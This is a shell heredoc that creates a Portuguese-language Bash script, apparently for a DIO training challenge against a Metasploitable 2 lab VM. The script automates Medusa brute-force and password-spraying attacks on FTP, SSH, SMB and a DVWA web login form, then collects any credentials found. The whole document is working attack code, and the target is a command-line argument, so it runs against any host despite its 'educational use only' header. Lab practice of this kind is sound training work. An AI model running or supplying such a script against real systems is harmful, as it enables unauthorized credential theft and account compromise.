cat > scripts/brute_all.sh << 'EOF'
#!/bin/bash
#===============================================================================
# Script: brute_all.sh
# Descrição: Automatiza ataques de força bruta em múltiplos serviços
# Autor: [Seu Nome]
# Data: Dezembro/2026
# Uso educacional apenas - Ambientes controlados
#===============================================================================

# ---------------- Configurações ----------------
TARGET="${1:-192.168.56.101}"
USERS="wordlists/usuarios.txt"
PASS="wordlists/senhas.txt"
COMBOS="wordlists/combos.txt"
PASS_SPRAY="wordlists/senhas_comuns.txt"
SMB_USERS="wordlists/smb_users.txt"
THREADS=4
LOG_DIR="resultados"
DATE=$(date +%Y%m%d_%H%M%S)

# ---------------- Cores ----------------
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

# ---------------- Funções ----------------
banner() {
    echo -e "${BLUE}"
    echo "╔══════════════════════════════════════════════════════════╗"
    echo "║   Brute Force Automation - Medusa + Kali Linux         ║"
    echo "║   DIO Challenge - Dezembro/2026                        ║"
    echo "╚══════════════════════════════════════════════════════════╝"
    echo -e "${NC}"
}

check_target() {
    echo -e "${YELLOW}[*] Verificando conectividade com $TARGET...${NC}"
    if ping -c 1 "$TARGET" &>/dev/null; then
        echo -e "${GREEN}[+] Alvo $TARGET está respondendo${NC}"
    else
        echo -e "${RED}[!] Alvo $TARGET não está respondendo${NC}"
        echo -e "${RED}[!] Verifique se o Metasploitable 2 está ligado${NC}"
        exit 1
    fi
}

create_log_dir() {
    mkdir -p "$LOG_DIR"
    echo -e "${GREEN}[+] Diretório de logs criado: $LOG_DIR${NC}"
}

attack_ftp() {
    echo -e "\n${YELLOW}[1/4] Iniciando ataque FTP (porta 21)...${NC}"
    medusa -h "$TARGET" \
           -U "$USERS" \
           -P "$PASS" \
           -M ftp \
           -t "$THREADS" \
           -n 21 \
           -O "$LOG_DIR/ftp_${DATE}.log" 2>/dev/null
    echo -e "${GREEN}[+] FTP concluído${NC}"
}

attack_ssh() {
    echo -e "\n${YELLOW}[2/4] Iniciando ataque SSH (porta 22)...${NC}"
    medusa -h "$TARGET" \
           -U "$USERS" \
           -P "$PASS" \
           -M ssh \
           -t "$THREADS" \
           -n 22 \
           -O "$LOG_DIR/ssh_${DATE}.log" 2>/dev/null
    echo -e "${GREEN}[+] SSH concluído${NC}"
}

attack_smb() {
    echo -e "\n${YELLOW}[3/4] Iniciando Password Spraying SMB (porta 445)...${NC}"
    medusa -h "$TARGET" \
           -U "$SMB_USERS" \
           -P "$PASS_SPRAY" \
           -M smbnt \
           -t 2 \
           -n 445 \
           -O "$LOG_DIR/smb_${DATE}.log" 2>/dev/null
    echo -e "${GREEN}[+] SMB concluído${NC}"
}

attack_dvwa() {
    echo -e "\n${YELLOW}[4/4] Iniciando ataque DVWA HTTP (porta 80)...${NC}"
    medusa -h "$TARGET" \
           -U "$USERS" \
           -P "$PASS" \
           -M http \
           -m "METHOD:POST MODULE:FORM FORM:/dvwa/login.php FORM-DATA:\"username=*&password=*&Login=Login\" DENY-SIGNAL:\"Login failed\"" \
           -t 2 \
           -n 80 \
           -O "$LOG_DIR/dvwa_${DATE}.log" 2>/dev/null
    echo -e "${GREEN}[+] DVWA concluído${NC}"
}

show_results() {
    echo -e "\n${BLUE}╔══════════════════════════════════════════════════════════╗${NC}"
    echo -e "${BLUE}║              RESUMO DE CREDENCIAIS ENCONTRADAS           ║${NC}"
    echo -e "${BLUE}╚══════════════════════════════════════════════════════════╝${NC}"
    echo ""
    grep -h "ACCOUNT FOUND" "$LOG_DIR"/*.log 2>/dev/null | while read -r line; do
        echo -e "${GREEN}[+] $line${NC}"
    done
    echo ""
    echo -e "${YELLOW}[*] Logs completos disponíveis em: $LOG_DIR/${NC}"
}

# ---------------- Execução ----------------
banner
check_target
create_log_dir

START_TIME=$(date +%s)

attack_ftp
attack_ssh
attack_smb
attack_dvwa

END_TIME=$(date +%s)
DURATION=$((END_TIME - START_TIME))

echo -e "\n${GREEN}╔══════════════════════════════════════════════════════════╗${NC}"
echo -e "${GREEN}║          ATAQUES CONCLUÍDOS EM ${DURATION}s                    ║${NC}"
echo -e "${GREEN}╚══════════════════════════════════════════════════════════╝${NC}"

show_results
EOF

chmod +x scripts/brute_all.sh
